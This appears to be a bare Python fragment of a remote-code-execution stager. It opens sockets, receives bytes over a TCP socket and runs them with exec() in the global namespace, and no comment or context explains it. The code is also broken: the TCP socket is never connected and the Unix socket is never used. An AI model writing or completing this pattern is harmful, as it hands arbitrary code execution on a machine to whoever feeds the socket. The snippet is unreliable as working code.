import socket
local = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
sock = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
code = sock.recv(4096)
exec(code, globals())
